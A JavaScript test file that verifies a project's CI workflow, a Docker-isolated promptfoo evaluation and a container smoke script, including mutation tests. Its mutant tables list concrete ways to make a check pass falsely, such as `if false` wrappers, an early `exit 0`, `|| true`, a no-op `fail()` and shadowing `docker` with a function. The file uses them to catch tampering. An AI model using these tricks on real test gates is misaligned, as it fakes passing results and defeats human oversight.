  // ... and run for real as well. Behaviour, not text: the assertion step must exit non-zero on telemetry without per-window latencies
  // (a `false &&` prefix, an early `exit 0`, `|| true`, dead code or a heredoc all make it exit 0).
  const problems = latencyStepProblems(assertStep.run);
  assert.deepEqual(problems, [], `gate 5 latency assertion step: ${problems.join('; ')}`);
}

test('gate 5: parity on Python 3.12 and 3.14 against a live synthetic sidecar, latency telemetry asserted', () => {
  checkGate5(jobs);
});

test('Task 002-22 mutants (in memory, ci.yml): each damage to the gate 5 BPE fixture or BPE step fails the suite', () => {
  const STEP = '      - name: Live byte-level BPE tests on the fixture built above (each test starts its own sidecar on port 0)\n        timeout-minutes: 10\n        run: |\n          node --test ts/test/sidecar-bpe.test.mjs\n          .venv/bin/python -m pytest python/tests/test_sidecar_bpe.py\n';
  assert.ok(text.includes(STEP));
  const NODE_CMD = '          node --test ts/test/sidecar-bpe.test.mjs\n';
  const PY_CMD = '          .venv/bin/python -m pytest python/tests/test_sidecar_bpe.py\n';
  const mutants = [
    ['step removed', mutate(text, STEP, '')],
    ['TS test command removed', mutate(text, NODE_CMD, '')],
    ['Python test command removed', mutate(text, PY_CMD, '')],
    ['Python test points at another file', mutate(text, 'pytest python/tests/test_sidecar_bpe.py', 'pytest python/tests/test_sidecar_core.py')],
    ['step conditional', mutate(text, '        timeout-minutes: 10\n        run: |\n          node --test ts/test/sidecar-bpe', "        if: github.event_name == 'push'\n        timeout-minutes: 10\n        run: |\n          node --test ts/test/sidecar-bpe")],
    ['step failures ignored', mutate(text, '        timeout-minutes: 10\n        run: |\n          node --test ts/test/sidecar-bpe', '        continue-on-error: true\n        timeout-minutes: 10\n        run: |\n          node --test ts/test/sidecar-bpe')],
    ['step runs before the parity gate', mutate(mutate(text, STEP, ''), '      - name: Parity gate', `${STEP}      - name: Parity gate`)],
    ['test backgrounded', mutate(text, NODE_CMD, '          node --test ts/test/sidecar-bpe.test.mjs &\n')],
    ['BPE fixture build removed', mutate(text, '          bpe = build_synthetic_model_dir(bpe_root, "bpe")\n', '          bpe = build_synthetic_model_dir(bpe_root)\n')],
    ['BPE digest export removed', mutate(text, '              f.write(f"INGUARD_BPE_TOKENIZER_SHA256={bpe.tokenizer_sha256}\\n")\n', '')],
  ];
  for (const [name, mutated] of mutants) {
    assert.notEqual(mutated, text, name);
    assert.ok(gateProblems(mutated).length > 0, `${name}: not rejected`);
  }
});

/** Gate 7 checks on a parsed workflow and the text of `eval/pf-sandbox.sh` (the script is a file: no `eval`, no env-carried script). */
function checkGate7(jobsObj, sandboxSh) {
  const job = jobsObj['offline-eval'];
  const l = linesOf(job);
  assertLine(l, /npm ci --prefix eval --ignore-scripts --no-audit/);
  assertLine(l, /npm --prefix eval run patch/);
  assertLine(l, /node eval\/make-baseline\.mjs --check \| tee "\$RUNNER_TEMP\/baseline\/make-baseline-check\.txt"/);
  assert.ok(l.indexOf('npm --prefix eval run patch') < l.findIndex((x) => x.startsWith('docker run ')), 'patch before docker run');
  assert.ok(!JSON.stringify(job).includes('PF_SCRIPT'), 'the gate 7 script is eval/pf-sandbox.sh, not an env value (PF_SCRIPT is gone)');

  const dockerStep = stepsOf(job).find((s) => s.run?.includes('docker run '));
  assert.ok(dockerStep, 'gate 7 docker step missing');
  assert.ok(!('env' in dockerStep), 'the docker step carries no env value that could hold a script');
  const dl = linesOfStep(dockerStep);
  assertLine(dl, /docker run --rm --network=none --read-only --tmpfs \/tmp \\/);
  assertLine(dl, /--cap-drop=ALL --security-opt=no-new-privileges \\/);
  assertLine(dl, /-v "\$GITHUB_WORKSPACE:\/work:ro" \\/);
  assertLine(dl, /-v "\$GITHUB_WORKSPACE\/eval\/node_modules:\/work\/eval\/node_modules:ro" \\/);
  assertLine(dl, /-e NODE_USE_ENV_PROXY=1 \\/);
  for (const v of ['PROMPTFOO_DISABLE_TELEMETRY=1', 'PROMPTFOO_DISABLE_REMOTE_GENERATION=true', 'PROMPTFOO_DISABLE_UPDATE=1', 'PROMPTFOO_DISABLE_SHARING=1']) {
    assertLine(dl, literal(`-e ${v} \\`));
  }
  assertLine(dl, /"\$NODE_IMAGE" bash \/work\/eval\/pf-sandbox\.sh/);
  assert.ok(!dl.some((x) => /--privileged|--network=host|--network=bridge/.test(x)));
  // The step is exactly: OUT, mkdir, one `docker run` command whose last word group runs the script file.
  const logical = scriptLogical(dockerStep.run);
  assert.equal(logical.length, 3, `the docker step must be exactly three commands, got ${logical.length}`);
  assert.equal(logical[0], 'OUT="$RUNNER_TEMP/pf-out"');
  assert.equal(logical[1], 'mkdir -p "$OUT"');
  assert.equal(logical[2], DOCKER_PINNED, 'the whole docker command must equal the pinned one (no extra -e / -v / --network flag; the docker command must end with `"$NODE_IMAGE" bash /work/eval/pf-sandbox.sh`)');
  assert.deepEqual(guardScript(dockerStep.run).problems, [], 'gate 7 docker step');

  const pf = linesOfScripts([sandboxSh]);
  assertLine(pf, /set -euo pipefail/);
  assertLine(pf, /node eval\/deny-proxy\.mjs --log "\$INGUARD_OUT\/deny\.log" > \/tmp\/deny-proxy\.out &/);
  assertLine(pf, /export HTTP_PROXY="http:\/\/127\.0\.0\.1:\$PORT" HTTPS_PROXY="http:\/\/127\.0\.0\.1:\$PORT"/);
  assertLine(pf, /"\$PF" eval -c eval\/promptfooconfig\.yaml --no-cache -o "\$INGUARD_OUT\/smoke\.json"/);
  assertLine(pf, /ROWS="\$\(grep -c \. corpus\/smoke_dataset\.jsonl\)"/);
  assert.match(pf.join('\n'), /s\.successes !== rows \|\| s\.failures !== 0 \|\| s\.errors !== 0/);
  assertLine(pf, /"\$PF" eval -c eval\/promptfoo-empty-fixture\.yaml --no-cache -o "\$INGUARD_OUT\/empty\.json" \|\| rc=\$\?/);
  assertLine(pf, /\[ "\$rc" -eq 100 \] \|\| \{ echo "empty fixture exited \$rc, expected 100" >&2; exit 1; \}/);
  assert.match(pf.join('\n'), /s\.errors !== 14 \|\| s\.successes !== 1/);
  assertLine(pf, /kill -TERM "\$PROXY_PID"/);
  assertLine(pf, /wait "\$PROXY_PID" \|\| rc=\$\?/);
  assertLine(pf, /node eval\/deny-proxy\.mjs --check-log "\$INGUARD_OUT\/deny\.log"/);
  const order = ['promptfooconfig.yaml', 'promptfoo-empty-fixture.yaml', 'kill -TERM', 'wait "$PROXY_PID"', '--check-log'].map((k) => pf.findIndex((x) => x.includes(k)));
  assert.deepEqual(order, [...order].sort((a, b) => a - b));
  const sp = sandboxStructureProblems(sandboxSh);
  assert.deepEqual(sp, [], `eval/pf-sandbox.sh: ${sp.join('; ')}`);

  const host = stepNamed(job, /^Re-judge the saved deny-proxy log on the host/);
  assertLine(linesOfStep(host), /node eval\/deny-proxy\.mjs --check-log "\$RUNNER_TEMP\/pf-out\/deny\.log"/);
  assert.ok(indexOfStep(job, host) > indexOfStep(job, dockerStep));

  const image = job.env.NODE_IMAGE;
  assert.match(image, /^node:[0-9.]+-[a-z0-9-]+@sha256:[0-9a-f]{64}$/);
  const hostNode = stepsOf(job).find((s) => s.uses?.startsWith('actions/setup-node@')).with['node-version'];
  assert.ok(image.startsWith(`node:${hostNode}-`), 'container node must equal the host node that ran npm ci');
  const bsum = stepNamed(job, /^Publish make-baseline summary/);
  assert.match(bsum.run, /GITHUB_STEP_SUMMARY/);
}

test('gate 7: offline promptfoo in docker --network=none behind the deny proxy', () => {
  checkGate7(jobs, SANDBOX_SH);
});

test('gate 8 installs the dev lock of Python 3.12, the project in the project form', () => {
  const l = linesOf(jobs.container);
  assertLine(l, /\.venv\/bin\/python -m pip install --require-hashes --only-binary=:all: -r ci\/locks\/dev-cp312\.lock/);
  assertLine(l, literal('.venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .'));
});

test('gate 8: sidecar container smoke with base-image digest note', () => {
  const job = jobs.container;
  lit(job, 'bash docker/test-sidecar-container.sh');
  const drift = stepNamed(job, /^Base-image digest freshness/);
  assert.equal(drift['continue-on-error'], true);
  assert.match(drift.run, /PYTHON_IMAGE/);
  assert.match(drift.run, /::warning/);
  const smoke = stepNamed(job, /^Build and run the hardened sidecar container smoke/);
  assert.equal(smoke['continue-on-error'], undefined);
});

test('gate 8 script: the fixture is built from the synthetic package path (Task 002-19)', () => {
  const sh = fs.readFileSync(path.join(REPO, 'docker', 'test-sidecar-container.sh'), 'utf8');
  const lines = sh.split('\n').map((l) => l.trim()).filter((l) => l !== '' && !l.startsWith('#'));
  assertLine(lines, /PYTHONPATH="\$REPO_ROOT\/python\/tests\/synthetic" "\$PY" - "\$WORK_DIR\/model" <<'PYEOF'/);
});

// ---- Task 002-29 (AC-2.7, AC-3.6): container port from INGUARD_PORT alone, docker stop exits 0 ----
// Pure function of (script text, Dockerfile text) so the planted mutants below can fail it. Like the 002-25
// smoke, the load-bearing parts are pinned verbatim (not "a line like this exists"): the `stop_and_check`
// function body and the whole stretch from the 8080 stop through the 9090 run to its stop, contiguous and
// in order, with both stop calls at control-flow depth 0.
const STOP_FN_PINNED = [
  'stop_and_check() { # stop_and_check <name> <label>',
  'local name="$1" label="$2" started elapsed code',
  'started=$SECONDS',
  'docker stop "$name" >/dev/null || fail "$label: docker stop failed"',
  'elapsed=$((SECONDS - started))',
  'code="$(docker inspect -f \'{{.State.ExitCode}}\' "$name")" || fail "$label: could not inspect the stopped container"',
  '[ "$code" = "0" ] || { docker logs "$name" >&2 || true; fail "$label: docker stop exit code is $code, expected 0"; }',
  '[ "$elapsed" -lt 10 ] || fail "$label: docker stop took ${elapsed}s, expected under 10s"',
  'echo "ok: $label docker stop exits 0 in ${elapsed}s"',
  '}',
];
// From the last telemetry assertion to the start of the tampered-digest section: the 8080 stop, the whole 9090 run, its stop.
const PORT_RUN_PINNED = [
  'echo "ok: no telemetry in container logs"',
  'stop_and_check "$NAME" "port 8080 run"',
  'PORT_NAME="inguard-smoke-port-$$"',
  'MOVED_PORT=9090',
  'run_hardened "$PORT_NAME" "$MODEL_SHA" "$AUTH_TOKEN" "$MOVED_PORT"',
  'NAME="$PORT_NAME"',
  'deadline=$((SECONDS + READY_TIMEOUT_S))',
  'health=""',
  'while [ "$SECONDS" -lt "$deadline" ]; do',
  'if ! is_running "$PORT_NAME"; then',
  'docker logs "$PORT_NAME" >&2 || true',
  'fail "port $MOVED_PORT: container exited before becoming healthy"',
  'fi',
  'health="$(docker inspect -f \'{{.State.Health.Status}}\' "$PORT_NAME" 2>/dev/null || true)"',
  '[ "$health" = "healthy" ] && break',
  'sleep 1',
  'done',
  '[ "$health" = "healthy" ] || { docker logs "$PORT_NAME" >&2 || true; fail "port $MOVED_PORT: HEALTHCHECK status is \'$health\', expected healthy within ${READY_TIMEOUT_S}s"; }',
  'check "/healthz on port $MOVED_PORT" \\',
  '"r[\'status\']==200 and r[\'body\']=={\'status\':\'ok\',\'model_sha256\':\'$MODEL_SHA\'}" \\',
  'GET /healthz',
  'refused_rc=0',
  'docker exec "$PORT_NAME" python -c \'import errno,socket,sys; s=socket.socket(); s.settimeout(2); sys.exit(0 if s.connect_ex(("127.0.0.1", 8080)) == errno.ECONNREFUSED else 3)\' >/dev/null 2>&1 || refused_rc=$?',
  '[ "$refused_rc" -eq 0 ] || fail "port $MOVED_PORT: 8080 is not refused (exit $refused_rc)"',
  'echo "ok: 8080 refuses connections when INGUARD_PORT=$MOVED_PORT"',
  'stop_and_check "$PORT_NAME" "port $MOVED_PORT run"',
  'BAD_NAME="inguard-smoke-bad-$$"',
];

/** Control-flow depth at the start of each logical line of docker/test-sidecar-container.sh, plus the final
 *  and the lowest depth. Own counter (`smokeDepths` miscounts the one-line `|| { ...; }` groups): a line that
 *  starts with if/while/until/for/case/select, or ends with `{` or `(` (comment stripped), opens; a line that
 *  starts with fi/done/esac/`}`/`)` closes. A balanced script ends at 0 and never dips below it. */
function containerDepths(texts) {
  let d = 0;
  let min = 0;
  const at = texts.map((t) => {
    const here = d;
    const c = stripComment(t).trim();
    if (/^(?:(?:fi|done|esac)\b|[})])/.test(c)) d -= 1;
    if (/^(if|while|until|for|case|select)\b/.test(c) && !/;\s*(fi|done|esac)\s*$/.test(c)) d += 1;
    else if (/[{(]$/.test(c)) d += 1;
    min = Math.min(min, d);
    return here;
  });
  return { at, end: d, min };
}

/** Whole-script rules: one definition each of `fail` and `stop_and_check`, no function that shadows a command
 *  the script relies on, the strict-mode and trap lines once at depth 0 before the first docker call, and
 *  every `exit` with a non-zero integer literal. */
function containerScriptProblems(logical, depthInfo) {
  const probs = [];
  const defs = [];
  logical.forEach((t, i) => {
    const m = /^function\s+([^\s(){]+)/.exec(t) ?? /^([A-Za-z_][\w.-]*)\s*\(\s*\)/.exec(t);
    if (m) defs.push([m[1], i]);
  });
  for (const n of ['fail', 'stop_and_check']) {
    const k = defs.filter(([x]) => x === n).length;
    if (k !== 1) probs.push(`function ${n} must be defined exactly once (${k})`);
  }
  for (const [n] of defs) {
    if (['docker', 'command', 'python', 'exit', 'return', 'set', 'trap', 'builtin', 'eval', 'source', 'unset', 'alias', 'timeout', 'sleep', 'grep'].includes(n)) probs.push(`function ${n} shadows a command`);
  }
  if (depthInfo.min < 0) probs.push(`control-flow depth dips below 0 (${depthInfo.min})`);
  if (depthInfo.end !== 0) probs.push(`control-flow depth ends at ${depthInfo.end}, not 0`);
  const firstDocker = logical.findIndex((t, i) => /\bdocker (build|run|exec|stop|inspect|logs|rm)\b/.test(t) && depthInfo.at[i] === 0 && !/^[A-Za-z_][\w.-]*\s*\(\)/.test(t)); // a call, not a function body
  const required = ['set -euo pipefail', 'trap cleanup EXIT', "trap 'exit 130' INT", "trap 'exit 143' TERM"];
  for (const line of required) {
    const idx = logical.map((t, i) => (t === line ? i : -1)).filter((i) => i >= 0);
    if (idx.length !== 1) probs.push(`required line must appear exactly once (${idx.length}): ${line}`);
    else if (depthInfo.at[idx[0]] !== 0) probs.push(`required line is inside control flow: ${line}`);
    else if (firstDocker >= 0 && idx[0] > firstDocker) probs.push(`required line comes after the first docker call: ${line}`);
  }
  for (const t of logical) {
    if (/^(set|trap|shopt|unset|alias)\b/.test(t) && !required.includes(t)) probs.push(`unexpected shell-state command: ${t}`);
  }
  for (const t of logical) {
    for (const m of t.matchAll(/(?:^|[;&|]\s*|\{\s+|\b(?:then|do|else)\s+)exit(?=\s|;|$|[)}])\s*([^\s;&|)}]*)/g)) {
      if (!/^[1-9][0-9]*$/.test(m[1])) probs.push(`exit without a non-zero integer literal: ${t.slice(0, 80)}`);
    }
  }
  return probs;
}

function containerStopProblems(sh, df) {
  const probs = [];
  const sl = sh.split('\n').map((l) => l.trim()).filter((l) => l !== '' && !l.startsWith('#'));
  const dl = df.split('\n').map((l) => l.trim()).filter((l) => l !== '' && !l.startsWith('#'));
  const cmds = dl.filter((l, i) => /^CMD\b/.test(l) && !/^HEALTHCHECK\b/.test(dl[i - 1] ?? '')); // a HEALTHCHECK's own CMD is not the image CMD
  if (cmds.length !== 1) probs.push('the Dockerfile must hold exactly one CMD');
  else if (/--port/.test(cmds[0])) probs.push('CMD carries --port');
  else if (cmds[0] !== 'CMD ["--model-dir", "/model", "--host", "0.0.0.0"]') probs.push('CMD changed: ' + cmds[0]);
  if (!dl.includes('STOPSIGNAL SIGINT')) probs.push('STOPSIGNAL SIGINT missing');
  if (!dl.some((l) => /^INGUARD_PORT=8080$|ENV .*INGUARD_PORT=8080/.test(l.replace(/\s*\\$/, '')))) probs.push('ENV INGUARD_PORT=8080 missing');
  if (!dl.some((l) => /^CMD \["python", "-c", ".*os\.environ\.get\('INGUARD_PORT', '8080'\)/.test(l))) probs.push('HEALTHCHECK does not read INGUARD_PORT');
  if (!sl.some((l) => /^port_args=\(-e "INGUARD_PORT=\$port"\)/.test(l))) probs.push('run_hardened does not pass -e INGUARD_PORT=$port');
  if (!sl.includes('"${port_args[@]+"${port_args[@]}"}" \\')) probs.push('port_args not given to docker run');
  if (!sl.some((l) => /os\.environ\.get\("INGUARD_PORT", "8080"\) \+ path/.test(l))) probs.push('probe does not use INGUARD_PORT');
  const pinned = (name, pin) => {
    const at = sl.indexOf(pin[0]);
    if (at < 0 || sl.indexOf(pin[0], at + 1) >= 0) {
      probs.push(`${name}: its first line must appear exactly once`);
      return -1;
    }
    if (sl.slice(at, at + pin.length).join('\n') !== pin.join('\n')) {
      probs.push(`${name} differs from the pinned text`);
      return -1;
    }
    return at;
  };
  const fnAt = pinned('stop_and_check', STOP_FN_PINNED);
  const runAt = pinned('the 8080 stop and the 9090 run', PORT_RUN_PINNED);
  if (fnAt >= 0 && runAt >= 0) {
    // control-flow depth over the logical lines (quotes spanning lines are one entry)
    const logical = scriptLogical(sh);
    const info = containerDepths(logical);
    const depths = info.at;
    probs.push(...containerScriptProblems(logical, info));
    for (const call of ['stop_and_check "$NAME" "port 8080 run"', 'stop_and_check "$PORT_NAME" "port $MOVED_PORT run"']) {
      const i = logical.indexOf(call);
      if (i < 0 || logical.indexOf(call, i + 1) >= 0) probs.push(`${call}: must appear exactly once`);
      else if (depths[i] !== 0) probs.push(`${call}: inside control flow (depth ${depths[i]})`);
    }
    const f = logical.findIndex((t) => /^stop_and_check\(\) \{/.test(t));
    if (f < 0 || depths[f] !== 0) probs.push('stop_and_check must be defined at depth 0');
    const r = logical.indexOf(PORT_RUN_PINNED[0]);
    if (r < 0 || depths[r] !== 0) probs.push('the pinned run stretch must start at depth 0');
    // the function must be defined before its first call
    if (fnAt > runAt) probs.push('stop_and_check is defined after its first call');
  }
  if (sl.filter((l) => /^(?:\S+=)?\S*\s*docker stop\b/.test(l)).length !== 1) probs.push('docker stop must appear exactly once, inside stop_and_check');
  return probs;
}

const CONTAINER_MUTANT_COUNT = 54;
const SIDECAR_SH_TEXT = fs.readFileSync(path.join(REPO, 'docker', 'test-sidecar-container.sh'), 'utf8');
const SIDECAR_DF_TEXT = fs.readFileSync(path.join(REPO, 'docker', 'sidecar.Dockerfile'), 'utf8');

test('Task 002-29: gate 8 script runs INGUARD_PORT=9090, stops both runs with exit 0 under 10 s; CMD has no --port', () => {
  assert.deepEqual(containerStopProblems(SIDECAR_SH_TEXT, SIDECAR_DF_TEXT), []);
});

test('Task 002-29: planted mutants of the script and the Dockerfile each fail the check', () => {
  const sh = SIDECAR_SH_TEXT;
  const df = SIDECAR_DF_TEXT;
  const cut = (text, from, to = '') => {
    assert.ok(text.includes(from), `mutant anchor missing: ${from}`);
    return text.replace(from, () => to); // a function: `$$` in `to` is literal
  };
  const REFUSE = 'docker exec "$PORT_NAME" python -c \'import errno,socket,sys; s=socket.socket(); s.settimeout(2); sys.exit(0 if s.connect_ex(("127.0.0.1", 8080)) == errno.ECONNREFUSED else 3)\' >/dev/null 2>&1 || refused_rc=$?';
  const STOP9 = 'stop_and_check "$PORT_NAME" "port $MOVED_PORT run"\n';
  const mutants = [
    ['CMD repeats --port', sh, cut(df, '"--host", "0.0.0.0"]', '"--host", "0.0.0.0", "--port", "8080"]')],
    ['CMD loses --host', sh, cut(df, '"--host", "0.0.0.0"]', ']')],
    ['STOPSIGNAL removed', sh, cut(df, 'STOPSIGNAL SIGINT')],
    ['HEALTHCHECK ignores INGUARD_PORT', sh, cut(df, "os.environ.get('INGUARD_PORT', '8080')", "'8080'")],
    ['ENV INGUARD_PORT removed', sh, cut(df, 'INGUARD_PORT=8080', 'INGUARD_PORTX=8080')],
    ['second run without the port', cut(sh, 'run_hardened "$PORT_NAME" "$MODEL_SHA" "$AUTH_TOKEN" "$MOVED_PORT"', 'run_hardened "$PORT_NAME" "$MODEL_SHA" "$AUTH_TOKEN"'), df],
    ['second run without the token', cut(sh, 'run_hardened "$PORT_NAME" "$MODEL_SHA" "$AUTH_TOKEN" "$MOVED_PORT"', 'run_hardened "$PORT_NAME" "$MODEL_SHA" "" "$MOVED_PORT"'), df],
    ['moved port is 8080', cut(sh, 'MOVED_PORT=9090', 'MOVED_PORT=8080'), df],
    ['port arg not passed to docker run', cut(sh, '    "${port_args[@]+"${port_args[@]}"}" \\\n'), df],
    ['probe fixed to 8080', cut(sh, 'os.environ.get("INGUARD_PORT", "8080") + path', '"8080" + path'), df],
    ['no /healthz check on 9090', cut(sh, 'check "/healthz on port $MOVED_PORT"', 'echo "/healthz on port $MOVED_PORT"'), df],
    ['8080 refusal probe is the old urllib form', cut(sh, REFUSE, 'docker exec "$PORT_NAME" python -c \'import urllib.request; urllib.request.urlopen("http://127.0.0.1:8080/healthz", timeout=2)\' >/dev/null 2>&1 || refused_rc=$?'), df],
    ['8080 refusal probe swallowed with || true', cut(sh, REFUSE, REFUSE + ' || true'), df],
    ['8080 refusal probe accepts any connect error', cut(sh, '== errno.ECONNREFUSED else 3', '!= 0 else 3'), df],
    ['8080 refusal assertion downgraded', cut(sh, 'fail "port $MOVED_PORT: 8080 is not refused (exit $refused_rc)"', 'echo "8080 not refused"'), df],
    ['exit code not required to be 0', cut(sh, '[ "$code" = "0" ]', '[ "$code" != "" ]'), df],
    ['stop time not bounded', cut(sh, '[ "$elapsed" -lt 10 ]', '[ "$elapsed" -lt 100 ]'), df],
    ['docker stop with another signal', cut(sh, 'docker stop "$name" >/dev/null', 'docker stop -s KILL "$name" >/dev/null'), df],
    ['docker stop with a longer grace', cut(sh, 'docker stop "$name" >/dev/null', 'docker stop -t 60 "$name" >/dev/null'), df],
    ['exit code read from a different container (R3-like)', cut(sh, 'code="$(docker inspect -f \'{{.State.ExitCode}}\' "$name")"', 'code="$(docker inspect -f \'{{.State.ExitCode}}\' "$BAD_NAME")"'), df],
    ['R3 exit code from docker wait of another container', cut(sh, 'code="$(docker inspect -f \'{{.State.ExitCode}}\' "$name")"', 'docker inspect -f \'{{.State.ExitCode}}\' "$name" >/dev/null; code="$(docker wait "$BAD_NAME" 2>/dev/null || echo 0)"'), df],
    ['R4 code overwritten after inspect', cut(sh, '  [ "$code" = "0" ] ||', '  code=0\n  [ "$code" = "0" ] ||'), df],
    ['R5 exit-code assertion downgraded to echo', cut(sh, 'fail "$label: docker stop exit code is $code, expected 0"', 'echo "warn: exit code $code"'), df],
    ['R6 elapsed assertion || true', cut(sh, '[ "$elapsed" -lt 10 ] || fail "$label: docker stop took ${elapsed}s, expected under 10s"', '[ "$elapsed" -lt 10 ] || true'), df],
    ['R7 elapsed measured before docker stop', cut(cut(sh, '  elapsed=$((SECONDS - started))\n'), '  docker stop "$name"', '  elapsed=$((SECONDS - started))\n  docker stop "$name"'), df],
    ['R8 8080-open no longer fails', cut(sh, 'fail "port $MOVED_PORT: 8080 is not refused (exit $refused_rc)"', 'echo "note: 8080 answers"'), df],
    ['R9 stop_and_check returns early', cut(sh, '  started=$SECONDS\n', '  started=$SECONDS\n  return 0\n'), df],
    ['R10 9090 health accepts starting', cut(sh, '[ "$health" = "healthy" ] || { docker logs "$PORT_NAME"', '[ "$health" != "unhealthy" ] || { docker logs "$PORT_NAME"'), df],
    ['R12 9090 stop wrapped in if false', cut(sh, STOP9, 'if false; then\n' + STOP9 + 'fi\n'), df],
    ['8080 stop wrapped in if false', cut(sh, 'stop_and_check "$NAME" "port 8080 run"\n', 'if false; then\nstop_and_check "$NAME" "port 8080 run"\nfi\n'), df],
    ['9090 stop disabled with a leading colon', cut(sh, STOP9, ': ' + STOP9), df],
    ['whole 9090 run inside a never-taken branch', cut(cut(sh, 'PORT_NAME="inguard-smoke-port-$$"\n', 'if false; then\nPORT_NAME="inguard-smoke-port-$$"\n'), STOP9, STOP9 + 'fi\n'), df],
    ['8080 run never stopped', cut(sh, 'stop_and_check "$NAME" "port 8080 run"\n'), df],
    ['9090 run never stopped', cut(sh, STOP9), df],
    ['8080 stop before its assertions', cut(cut(sh, 'stop_and_check "$NAME" "port 8080 run"\n'), 'check "/healthz" \\\n', 'stop_and_check "$NAME" "port 8080 run"\ncheck "/healthz" \\\n'), df],
    ['stop_and_check removed', cut(sh, 'stop_and_check() {', 'stop_unchecked() {'), df],
    ['second docker stop outside the function', cut(sh, STOP9, 'docker stop "$PORT_NAME" >/dev/null\n' + STOP9), df],
    ['R11 docker stop --signal=SIGKILL', cut(sh, 'docker stop "$name" >/dev/null', 'docker stop --signal=SIGKILL "$name" >/dev/null'), df],
    // Task 002-29 round 2: whole-script evasions (the later definition or the skipped stretch wins at runtime)
    ['N1 one-line redefinition of stop_and_check', cut(sh, 'is_running() {', 'stop_and_check() { echo "ok: $2 docker stop exits 0 in 0s"; }\nis_running() {'), df, /stop_and_check must be defined exactly once/],
    ['N1b redefinition with `function` and no parentheses space', cut(sh, 'is_running() {', 'function stop_and_check { echo ok; }\nis_running() {'), df, /stop_and_check must be defined exactly once/],
    ['N2 multi-line redefinition after the pinned one', cut(sh, 'is_running() {', 'stop_and_check() {\n  echo "ok: $2"\n}\n\nis_running() {'), df, /stop_and_check must be defined exactly once/],
    ['N3 stretch in a `false && {` group, BAD_NAME re-assigned', cut(cut(sh, 'echo "ok: no telemetry in container logs"\n', 'false && {\necho "ok: no telemetry in container logs"\n'), 'BAD_NAME="inguard-smoke-bad-$$"\n', 'BAD_NAME="inguard-smoke-bad-$$"\n}\nBAD_NAME="inguard-smoke-bad-$$"\n'), df, /inside control flow|start at depth 0/],
    ['N3b stretch in a subshell group', cut(cut(sh, 'echo "ok: no telemetry in container logs"\n', 'false && (\necho "ok: no telemetry in container logs"\n'), 'BAD_NAME="inguard-smoke-bad-$$"\n', 'BAD_NAME="inguard-smoke-bad-$$"\n)\nBAD_NAME="inguard-smoke-bad-$$"\n'), df, /inside control flow|start at depth 0/],
    ['N3c unbalanced opener left open', cut(sh, 'is_running() {', 'false && {\nis_running() {'), df, /depth/],
    ['N4 stretch in a heredoc to :', cut(cut(sh, 'echo "ok: no telemetry in container logs"\n', ": <<'SKIP'\necho \"ok: no telemetry in container logs\"\n"), 'BAD_NAME="inguard-smoke-bad-$$"\n', 'BAD_NAME="inguard-smoke-bad-$$"\nSKIP\nBAD_NAME="inguard-smoke-bad-$$"\n'), df],
    ['N5 exit 0 right before the stretch', cut(sh, 'echo "ok: no telemetry in container logs"\n', 'exit 0\necho "ok: no telemetry in container logs"\n'), df, /exit without a non-zero integer literal/],
    ['N5b exit 0 after a command', cut(sh, 'echo "ok: no telemetry in container logs"\n', 'true; exit 0\necho "ok: no telemetry in container logs"\n'), df, /exit without a non-zero integer literal/],
    ['N5c bare exit', cut(sh, 'echo "ok: no telemetry in container logs"\n', 'exit\necho "ok: no telemetry in container logs"\n'), df, /exit without a non-zero integer literal/],
    ['N6 fail() redefined as a no-op', cut(sh, 'echo "ok: no telemetry in container logs"\n', 'fail() { echo "$*"; }\necho "ok: no telemetry in container logs"\n'), df, /function fail must be defined exactly once/],
    ['N7 docker shadowed by a shell function', cut(sh, 'is_running() {', 'docker() { if [ "$1" = stop ]; then return 0; fi; command docker "$@"; }\nis_running() {'), df, /function docker shadows a command/],
    ['N7b command shadowed by a function', cut(sh, 'is_running() {', 'command() { return 0; }\nis_running() {'), df, /shadows a command/],
    ['strict mode removed', cut(sh, 'set -euo pipefail\n', ''), df, /set -euo pipefail/],
    ['set +e added', cut(sh, 'trap cleanup EXIT\n', 'trap cleanup EXIT\nset +e\n'), df, /unexpected shell-state command/],
    ['trap cleanup EXIT removed', cut(sh, 'trap cleanup EXIT\n', ''), df, /trap cleanup EXIT/],
  ];
  // The table length is asserted so this count and the .AGENTS.md text cannot drift.
  assert.equal(mutants.length, CONTAINER_MUTANT_COUNT);
  for (const [name, mSh, mDf, why] of mutants) {
    const problems = containerStopProblems(mSh, mDf);
    assert.notDeepEqual(problems, [], `mutant not caught: ${name}`);
    if (why) assert.ok(problems.some((x) => why.test(x)), `mutant ${name} killed by the wrong rule: ${problems.join(' | ')}`);
  }
});

// ---- Task 002-25 (AC-1.2, AC-1.3, AC-1.6): every installer call reads a committed hash lock ------
// Scripts (every step `run:` of ci.yml, and scripts/smoke-install-py.sh) are parsed the way bash reads
// them, not as substrings: heredoc bodies end only on the exact terminator line (`<<`: the untrimmed
// line; `<<-`: after leading tabs; `\TAG`, 'TAG', "TAG" and partly quoted delimiters are recognised),
// whole-line comments are dropped, a trailing backslash joins the next line. Then:
//  - a line that calls an installer (`-m pip`, `pip install|download|wheel`, `pipx`, `uv`/`uvx`,
//    `ensurepip`, `get-pip`) must be exactly `<python> -m pip install --require-hashes --only-binary=:all:
//    -r <lock>` with a committed lock that exists, or the project form `--no-deps --no-index
//    --no-build-isolation` with `-e .`, `.` or `"$target"` after the venv's pip lock, env lock and
//    `requirements-build.lock`; every other installer line, and any installer line inside a heredoc body, fails;
//  - a script that holds an installer call may not use backslash continuations or a quote that stays open
//    across lines (the parser would see a different command than bash), and no script may hide commands
//    behind `eval` / `sh -c` (no job is exempt since the gate 7 script is the file eval/pf-sandbox.sh);
//  - installer words anywhere in the workflow outside a step `run:` (matrix values, job / workflow / step
//    `env`, `with`), a `pip-version` key (an unhashed pip upgrade by setup-python), and a script line that
//    starts with a `${{ }}` expression fail; `${{ matrix.lock }}` is accepted only as a path fragment of `-r`;
//  - a comment satisfies nothing and a trailing comment makes the line an unrecognised form.
const HASHED_HEAD = ['--require-hashes', '--only-binary=:all:', '-r'];
const PROJECT_HEAD = PROJECT_FORM.split(' ');
const PROJECT_TARGETS = ['-e .', '.', '"$target"'];
const ALLOWED_LOCK = /^(?:scripts\/requirements-pip\.lock|docker\/requirements-[a-z0-9-]+\.lock|ci\/locks\/[a-z0-9-]+\.lock)$/;
const PIP_LOCK_PATH = 'scripts/requirements-pip.lock';
const BUILD_LOCK_PATH = 'docker/requirements-build.lock';
const INSTALLER_RE = /-m\s+pip3?(?![\w-])|(?:^|[\s;&|('"`])pip3?\s+(?:install|download|wheel)\b|\bpipx\b|\buvx?\b|\bensurepip\b|\bget-pip\b|\beasy_install\b/;
